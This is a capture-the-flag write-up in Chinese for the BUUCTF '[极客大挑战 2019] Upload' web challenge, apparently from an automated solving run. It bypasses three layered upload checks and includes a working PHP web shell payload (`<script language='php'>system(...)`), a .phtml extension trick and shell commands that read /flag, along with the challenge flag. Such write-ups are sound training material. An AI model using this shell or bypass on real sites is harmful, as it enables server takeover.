# [极客大挑战 2019] Upload · 图片检查之后还有两道门

- 日期：2026-11-12（连刷 11 题 · 第 5 题）
- 方向：Web / 文件上传（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{6ec52d71-2647-4f18-86c5-56c50701a233}`

## 信号

三层校验，按顺序给出不同文案：

| 输入 | 响应 | 说明 |
|---|---|---|
| 无效内容 + 任意后缀 | `Not image!` | 先查图片内容（`getimagesize` 类） |
| 有效 GIF + `x.php` | `NOT！php!` | 再查后缀，精确拦 `php` |
| 有效 GIF + `x.gif`（含 `<?`） | `NO! HACKER! your file included '<?'` | 再查内容，只拦 `<?` |
| 有效 GIF + `x.phtml`（含 `<?`） | 同上报 `<?` | `.phtml` 后缀不被拦 |

## 假设与排序

- **H1**：校验顺序是 内容 → 后缀 → 内容关键字，逐层绕过。
- H2：`.htaccess` / `.user.ini` 走 `auto_prepend_file` → 纯文本过不了第一层"必须是图片"，排除。
- H3：图片马 + 解析漏洞 → 需要可执行后缀，且内容仍需 PHP 代码。

## 验证

1. 先做**真正有效**的 1x1 GIF（`GIF89a...;`），确认 `x.gif` 能过第一层并拿到落盘路径 `./upload/<md5>.gif`（名字 md5 化、后缀保留）。
2. 内容过滤只查 `<?`：改用 PHP 5 的 `<script language="php">system($_GET["c"]);</script>`，不含 `<?` → 上传 `x.phtml` 成功。
3. 访问 `/upload/<md5>.phtml?c=id` → `uid=33(www-data)`，执行成功。
4. `?c=ls /;cat /flag` 拿 flag。

## 突破口

三层门的关键是**它们查的东西不重叠**：图片头管"像不像图"，后缀管"叫什么名"，`<?` 管"有没有 PHP 开始标签"。`<script language="php">` 是 PHP 5 的合法标签，恰好不在 `<?` 这一层里——不是"变形"，是**换一种等价语法**。

## 陷阱

- 测试马必须是**真正能过 `getimagesize` 的文件**，只有 `GIF89a` 字符串不够（之前探测全被 `Not image!` 误判为"后缀全封"）。
- 上传后名字被 md5 重命名，必须从响应里的 `./upload/...` 取实际路径，不能猜原文件名。

## 沉淀

- playbook「多层上传校验：逐层换等价物」；复用 `web_upload_bypass.py` 的思路（但它默认字段/附加参数不全，需手补 `submit`）。
